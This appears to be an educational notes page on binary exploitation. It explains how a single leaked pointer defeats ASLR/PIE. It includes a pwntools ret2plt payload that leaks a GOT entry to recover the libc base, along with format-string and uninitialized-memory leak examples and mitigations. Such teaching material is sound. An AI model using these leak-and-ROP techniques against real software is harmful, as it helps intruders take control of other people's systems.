# Address leak

> Obtain a single runtime pointer (libc, heap, stack, or PIE base) so all other addresses follow by fixed offset, defeating ASLR/PIE.

## Mechanism

!!! note
    ASLR/PIE randomize the *base* at which an object (libc, the PIE binary, the
    heap, the stack) is loaded each run, so addresses cannot be hardcoded. But
    randomization only **shifts the base** — every symbol inside a mapped
    object stays at a constant offset from it. Therefore a single leaked
    pointer of known identity reveals the base:
    `base = leaked - known_offset`, and the entire address space becomes
    computable.

The GOT is the canonical leak target: it lives inside the binary (constant
offset from the PIE base) yet stores the *live, randomized* libc address of
each imported function. Leaking one GOT entry yields the libc base.

## Walkthrough

**GOT leak via `puts@plt`** (ret2plt, x86-64) — print a GOT entry, then return
to `main` to re-exploit with the libc base known:

```python
from pwn import *
payload = flat(
    b'A'*padding,
    POP_RDI, elf.got['puts'],   # rdi = &GOT[puts]
    elf.plt['puts'],            # puts(&GOT[puts]) -> prints live libc addr
    elf.symbols['main'],        # loop back to re-exploit
)
p.sendline(payload)
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
log.info("libc base: %#x", libc.address)
```

**Format-string `%p` leak** — walk the stack and pick the slot that is a
stack/PIE/libc pointer:

```text
input:  %6$p
output: 0x7ffff7a5d780     # a libc pointer; subtract its known offset
```

**Uninitialized-memory leak** — reading a struct/buffer field the program
never zeroed returns residual libc/heap pointers (overlaps with
[uninitialized pointer access](access-of-uninitialized-pointer.md)).

Expected behavior in each case: the program emits a raw runtime pointer;
subtract the symbol's offset to recover the base, then build a
[ret2libc](ret2libc.md) / ROP chain with hardcoded targets.

## Mitigation

- The leak is the *enabler*, not the bug — defenses target the underlying
  vulnerability (format string, OOB read, uninitialized memory).
- Full RELRO + restricted output (no `puts` of attacker addresses), and
  zeroing sensitive buffers, reduce leak surface.
- A leak alone is harmless; it must be paired with a control-flow primitive.

## References

- [PLT and GOT — ir0nstone Notes](https://ir0nstone.gitbook.io/notes/binexp/stack/aslr/plt_and_got)
- [ASLR — ir0nstone Notes](https://ir0nstone.gitbook.io/notes/binexp/stack/aslr)
